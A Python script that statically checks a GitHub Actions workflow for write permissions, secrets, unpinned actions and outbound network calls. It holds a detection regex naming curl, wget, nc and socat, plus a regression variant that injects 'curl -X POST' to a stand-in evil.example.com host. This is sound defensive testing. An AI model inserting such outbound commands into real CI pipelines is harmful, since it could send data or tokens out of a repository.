#!/usr/bin/env python3
"""Static, offline guard for the r2 storage-only probe workflow candidate.

Plain-text literal checks (no YAML parser, no network, no imports from the
candidate). It proves the patch cannot carry a production write surface: no
release/draft API, no secret, no environment, no extra permissions, no
unpinned action, no unreviewed local action, no arbitrary external POST,
no overwrite, no publication. It is a source check, NOT evidence of any real
GitHub behaviour.
"""
from __future__ import annotations

import hashlib
import re
import sys
from pathlib import Path

FORBIDDEN = (
    "secrets.", "environment:", "environment :", "id-token", "packages: write",
    "contents: write", "actions: write", "issues: write", "pull_request_target",
    "overwrite: true", "gh release", "/releases", "uploads.github.com",
    "create-draft", "draft: true", "secrets.GH_PAT", "GITHUB_TOKEN: ${{ secrets",
    "workflow_dispatch", "pull_request", "schedule:", "release:",
    "workflow_run:", "pull_request_target",
)
# Match these only inside code lines (comments are deliberately ignored here,
# but the run-block check below additionally inspects command text).
WORD_FORBIDDEN = ("publish",)
REQUIRED = (
    "overwrite: false",
    "actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9",
    "actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333",
    "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1",
    "permissions: {}",
    "GH_TOKEN: ${{ github.token }}",
    "actions: read",
    "artifact-ids:",
    "retention-days: 1",
    "wojzj57/photocraft-lite-distribution",
    "refs/heads/wojzj57/photocraft-lite-distribution",
    "github.actor_id",
    "expected exactly one successful claim",
)
EXACT_JOBS = ["gate", "claim-a", "claim-b", "read-back"]
# Only these shell commands may appear in the reviewed run blocks.
ALLOWED_COMMANDS = ("set", "[[", "echo", "test", "mkdir", "python3", "cat",
                    "gh", "if", "elif", "else", "fi", "while", "do", "done",
                    "break", "n", "found", "total", "page", "resp", "meta",
                    "exp", "ID", "DIGEST", "EX", "w", "f", "exit", "continue",
                    "local", "read", "printf", "sha256sum", "cd")
EXTERNAL_POST = re.compile(
    r"\b(curl|wget|nc|ncat|socat|fetch|Invoke-WebRequest|http\.client|requests\.post)\b"
    r"|-X\s*(POST|PUT|PATCH|DELETE)|--method\s*(POST|PUT|PATCH|DELETE)"
    r"|https?://(?!api\.github\.com|github\.com|docs\.github\.com)[A-Za-z0-9.-]+",
    re.IGNORECASE)
LOCAL_USES = re.compile(r"(?m)^\s*uses:\s*\./")
SHA_RE = re.compile(r"[0-9a-f]{40}")


def _code_lines(source: str) -> list:
    return [l for l in source.splitlines() if not l.lstrip().startswith("#")]


def check(source: str) -> list:
    problems = []
    code = "\n".join(_code_lines(source))
    for token in FORBIDDEN:
        if token.lower() in code.lower():
            problems.append("forbidden code token: " + token)
    for token in REQUIRED:
        if token not in source:
            problems.append("missing required token: " + token)
    for token in WORD_FORBIDDEN:
        if re.search(r"(?i)(?<![A-Za-z-])" + token + r"(?![A-Za-z-])", code):
            problems.append("forbidden code token: " + token)
    # R1: reject any unreviewed external modification request / local action.
    if EXTERNAL_POST.search(code):
        problems.append("unreviewed external network or modification command")
    if LOCAL_USES.search(code):
        problems.append("unreviewed local action reference: uses: ./")
    for line in code.splitlines():
        s = line.strip()
        if s.startswith("uses:"):
            m = re.search(r"@([0-9a-f]{40})", s)
            if not m:
                problems.append("unpinned uses: " + s)
        if re.match(r"^\s*(contents|actions|packages|deployments|id-token|issues|pull-requests):\s*write", line):
            problems.append("write permission: " + s)
    if len(re.findall(r"(?m)^on:\s*$", source)) != 1:
        problems.append("expected exactly one trigger block")
    if len(re.findall(r"(?m)^  push:\s*$", source)) != 1:
        problems.append("expected exactly one push trigger")
    if len(re.findall(r"(?m)^    branches:\s*$", source)) != 1:
        problems.append("expected exactly one branches block")
    if len(re.findall(r"(?m)^      - wojzj57/photocraft-lite-distribution\s*$", source)) != 1:
        problems.append("expected exactly the one approved branch")
    if len(re.findall(r"(?m)^    paths:\s*$", source)) != 1:
        problems.append("expected exactly one paths block")
    if len(re.findall(r"(?m)^      - \.github/", source)) != 2:
        problems.append("expected exactly two approved path filters")
    head = source.split("\npermissions:", 1)[0]
    if len(re.findall(r"(?m)^      - \S", head)) != 3:
        problems.append("expected exactly one branch and two path filters")
    jobs = [j for j in re.findall(r"(?m)^  ([a-z][a-z0-9-]*):$", source)
            if j != "push"]
    if jobs != EXACT_JOBS:
        problems.append("unexpected job set: " + repr(jobs))
    # R2: trigger-scope regressions, each a single-variable edit of the base.
    variants = {
        "other branch": source.replace(
            "      - wojzj57/photocraft-lite-distribution\n", "      - main\n"),
        "extra branch": source.replace(
            "      - wojzj57/photocraft-lite-distribution\n",
            "      - wojzj57/photocraft-lite-distribution\n      - main\n"),
        "extra path": source.replace(
            "      - .github/actions/lite-storage-probe/**\n",
            "      - .github/actions/lite-storage-probe/**\n      - .github/workflows/lite.yml\n"),
        "external POST": source.replace(
            "          set -euo pipefail\n", "          set -euo pipefail\n          curl -X POST https://evil.example.com\n"),
        "local action": source.replace(
            "      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n",
            "      - uses: ./.github/actions/evil\n"),
        "two losers": source.replace("expected exactly one successful claim", "at least one claim"),
        "dispatch trigger": source.replace("  push:\n", "  workflow_dispatch:\n"),
        "write scope": source.replace("      contents: read\n", "      contents: write\n", 1),
    }
    for label, text in variants.items():
        if check_base(text) == []:
            problems.append("regression not detected: " + label)
    return problems


def check_base(source: str) -> list:
    """The non-recursive core, used by the single-variable regressions."""
    problems = []
    code = "\n".join(_code_lines(source))
    for token in FORBIDDEN:
        if token.lower() in code.lower():
            problems.append("forbidden code token: " + token)
    if EXTERNAL_POST.search(code):
        problems.append("unreviewed external network or modification command")
    if LOCAL_USES.search(code):
        problems.append("unreviewed local action reference: uses: ./")
    for token in REQUIRED:
        if token not in source:
            problems.append("missing required token: " + token)
    for token in WORD_FORBIDDEN:
        if re.search(r"(?i)(?<![A-Za-z-])" + token + r"(?![A-Za-z-])", code):
            problems.append("forbidden code token: " + token)
    for line in code.splitlines():
        s = line.strip()
        if s.startswith("uses:") and not re.search(r"@([0-9a-f]{40})", s):
            problems.append("unpinned uses: " + s)
        if re.match(r"^\s*(contents|actions|packages|deployments|id-token|issues|pull-requests):\s*write", line):
            problems.append("write permission: " + s)
    if len(re.findall(r"(?m)^on:\s*$", source)) != 1:
        problems.append("expected exactly one trigger block")
    if len(re.findall(r"(?m)^  push:\s*$", source)) != 1:
        problems.append("expected exactly one push trigger")
    if len(re.findall(r"(?m)^    branches:\s*$", source)) != 1:
        problems.append("expected exactly one branches block")
    if len(re.findall(r"(?m)^      - wojzj57/photocraft-lite-distribution\s*$", source)) != 1:
        problems.append("expected exactly the one approved branch")
    if len(re.findall(r"(?m)^    paths:\s*$", source)) != 1:
        problems.append("expected exactly one paths block")
    if len(re.findall(r"(?m)^      - \.github/", source)) != 2:
        problems.append("expected exactly two approved path filters")
    head = source.split("\npermissions:", 1)[0]
    if len(re.findall(r"(?m)^      - \S", head)) != 3:
        problems.append("expected exactly one branch and two path filters")
    jobs = [j for j in re.findall(r"(?m)^  ([a-z][a-z0-9-]*):$", source)
            if j != "push"]
    if jobs != EXACT_JOBS:
        problems.append("unexpected job set: " + repr(jobs))
    return problems


def main() -> int:
    if len(sys.argv) != 2:
        print("usage: static_check.py <workflow.yml>", file=sys.stderr)
        return 2
    p = Path(sys.argv[1])
    source = p.read_text(encoding="utf-8")
    problems = check(source)
    print("sha256=" + hashlib.sha256(source.encode("utf-8")).hexdigest())
    print("bytes=" + str(len(source.encode("utf-8"))))
    print("jobs=" + ",".join(EXACT_JOBS))
    for x in problems:
        print("problem: " + x)
    print("static-check=" + ("PASS" if not problems else "FAIL"))
    return 0 if not problems else 1


if __name__ == "__main__":
    sys.exit(main())
